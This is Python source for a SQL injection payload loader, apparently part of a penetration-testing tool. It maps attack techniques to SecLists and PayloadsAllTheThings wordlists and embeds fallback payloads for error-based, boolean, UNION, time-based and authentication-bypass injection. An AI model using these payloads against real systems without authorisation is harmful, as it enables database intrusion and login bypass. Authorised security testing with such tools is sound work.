"""WordlistLoader — load real SQLi payloads from seclists + PayloadsAllTheThings.

Auto-discovers wordlists from:
  - /usr/share/seclists/Fuzzing/Databases/SQLi/
  - PayloadsAllTheThings/SQL Injection/Intruder/
  - Tool's own SQL Injection/Intruder/ folder
  - Falls back to built-in payloads if none found
"""

import os
from typing import Dict, List, Optional

# ── Known wordlist paths ───────────────────────────────────────────────────────

_SECLISTS_BASE = "/usr/share/seclists/Fuzzing/Databases"
_PATT_BASE     = os.path.join(os.path.dirname(__file__), '../../SQL Injection/Intruder')
_PATT_BASE     = os.path.normpath(_PATT_BASE)

WORDLIST_MAP = {
    # technique -> list of candidate paths (first found wins, then merges)
    'error': [
        os.path.join(_SECLISTS_BASE, "SQLi/Generic-SQLi.txt"),
        os.path.join(_PATT_BASE, "Generic_ErrorBased.txt"),
        os.path.join(_SECLISTS_BASE, "SQLi/quick-SQLi.txt"),
    ],
    'boolean': [
        os.path.join(_SECLISTS_BASE, "SQLi/Generic-BlindSQLi.fuzzdb.txt"),
        os.path.join(_SECLISTS_BASE, "SQLi/Generic-SQLi.txt"),
        os.path.join(_PATT_BASE, "Generic_Fuzz.txt"),
    ],
    'union': [
        os.path.join(_PATT_BASE, "Generic_UnionSelect.txt"),
        os.path.join(_SECLISTS_BASE, "SQLi/Generic-SQLi.txt"),
    ],
    'time': [
        os.path.join(_PATT_BASE, "Generic_TimeBased.txt"),
        os.path.join(_SECLISTS_BASE, "SQLi/Generic-SQLi.txt"),
    ],
    'auth_bypass': [
        os.path.join(_SECLISTS_BASE, "SQLi/sqli.auth.bypass.txt"),
        os.path.join(_PATT_BASE, "Auth_Bypass.txt"),
        os.path.join(_PATT_BASE, "Auth_Bypass2.txt"),
    ],
    'polyglot': [
        os.path.join(_SECLISTS_BASE, "SQLi/SQLi-Polyglots.txt"),
        os.path.join(_PATT_BASE, "SQLi_Polyglots.txt"),
    ],
    'mysql': [
        os.path.join(_SECLISTS_BASE, "db2enumeration.fuzzdb.txt"),
        os.path.join(_PATT_BASE, "FUZZDB_MYSQL.txt"),
        os.path.join(_PATT_BASE, "FUZZDB_MySQL-WHERE_Time.txt"),
        os.path.join(_PATT_BASE, "FUZZDB_MySQL_ReadLocalFiles.txt"),
    ],
    'mssql': [
        os.path.join(_SECLISTS_BASE, "MSSQL-Enumeration.fuzzdb.txt"),
        os.path.join(_PATT_BASE, "FUZZDB_MSSQL.txt"),
        os.path.join(_PATT_BASE, "FUZZDB_MSSQL_Enumeration.txt"),
        os.path.join(_PATT_BASE, "FUZZDB_MSSQL-WHERE_Time.txt"),
    ],
    'postgresql': [
        os.path.join(_SECLISTS_BASE, "Postgres-Enumeration.fuzzdb.txt"),
        os.path.join(_PATT_BASE, "FUZZDB_Postgres_Enumeration.txt"),
    ],
    'oracle': [
        os.path.join(_PATT_BASE, "FUZZDB_Oracle.txt"),
    ],
    'fuzz': [
        os.path.join(_SECLISTS_BASE, "SQLi/Generic-SQLi.txt"),
        os.path.join(_PATT_BASE, "Generic_Fuzz.txt"),
        os.path.join(_SECLISTS_BASE, "SQLi/quick-SQLi.txt"),
    ],
}


class WordlistLoader:
    """Load and merge SQLi payloads from system wordlists."""

    def __init__(self, verbose: int = 0):
        self.verbose  = verbose
        self._cache: Dict[str, List[str]] = {}

    def load(self, technique: str, dedupe: bool = True,
             max_payloads: int = 500) -> List[str]:
        """
        Load payloads for a given technique.
        technique: 'error' | 'boolean' | 'union' | 'time' | 'auth_bypass' |
                   'polyglot' | 'mysql' | 'mssql' | 'postgresql' | 'oracle' | 'fuzz'
        """
        key = technique.lower()
        if key in self._cache:
            return self._cache[key]

        paths = WORDLIST_MAP.get(key, [])
        payloads = []

        for path in paths:
            loaded = self._read_file(path)
            if loaded:
                payloads.extend(loaded)

        if not payloads:
            if self.verbose:
                print(f"  [wordlist] No file found for '{technique}', using built-ins")
            payloads = self._builtin_fallback(key)

        # Clean + dedupe
        payloads = [p.strip() for p in payloads if p.strip() and not p.startswith('#')]
        if dedupe:
            seen = set()
            unique = []
            for p in payloads:
                if p not in seen:
                    seen.add(p)
                    unique.append(p)
            payloads = unique

        # Cap at max_payloads
        payloads = payloads[:max_payloads]

        if self.verbose:
            print(f"  [wordlist] {technique}: {len(payloads)} payloads loaded")

        self._cache[key] = payloads
        return payloads

    def load_all_sqli(self) -> List[str]:
        """Load all SQLi payloads merged + deduped."""
        all_payloads = []
        for key in WORDLIST_MAP:
            all_payloads.extend(self.load(key, dedupe=False))
        seen = set()
        result = []
        for p in all_payloads:
            if p not in seen:
                seen.add(p)
                result.append(p)
        return result

    def list_sources(self) -> Dict[str, List[str]]:
        """Show which files exist for each technique."""
        result = {}
        for tech, paths in WORDLIST_MAP.items():
            found = [p for p in paths if os.path.isfile(p)]
            result[tech] = found
        return result

    def _read_file(self, path: str) -> List[str]:
        if not os.path.isfile(path):
            return []
        try:
            with open(path, 'r', encoding='utf-8', errors='replace') as f:
                lines = f.readlines()
            if self.verbose >= 2:
                print(f"  [wordlist] Loaded {len(lines)} lines from {path}")
            return lines
        except Exception as e:
            if self.verbose:
                print(f"  [wordlist] Error reading {path}: {e}")
            return []

    def _builtin_fallback(self, technique: str) -> List[str]:
        """Minimal built-in payloads when no file found."""
        fallbacks = {
            'error': ["'", "''", '"', "`", "' OR '1", "' AND '1", "1'1",
                      "' AND 1=CONVERT(int,@@version)-- -",
                      "' AND extractvalue(1,concat(0x7e,version()))-- -"],
            'boolean': ["' AND '1'='1", "' AND '1'='2",
                        "' AND 1=1-- -", "' AND 1=2-- -",
                        '" AND "1"="1', '" AND "1"="2',
                        " AND 1=1-- -", " AND 1=2-- -"],
            'union': ["' UNION SELECT NULL-- -", "' UNION SELECT NULL,NULL-- -",
                      "' UNION SELECT NULL,NULL,NULL-- -",
                      "' ORDER BY 1-- -", "' ORDER BY 2-- -"],
            'time': ["' AND SLEEP(5)-- -", "' OR SLEEP(5)-- -",
                     "'; WAITFOR DELAY '0:0:5'-- -",
                     "' AND (SELECT pg_sleep(5))-- -"],
            'auth_bypass': ["' OR '1'='1'-- -", "' OR 1=1-- -",
                            "admin'-- -", "' OR 'x'='x"],
            'fuzz': ["'", '"', "`", "\\", "%27", "%22",
                     "1'", "1\"", "1`", "';", '";'],
        }
        return fallbacks.get(technique, fallbacks['fuzz'])
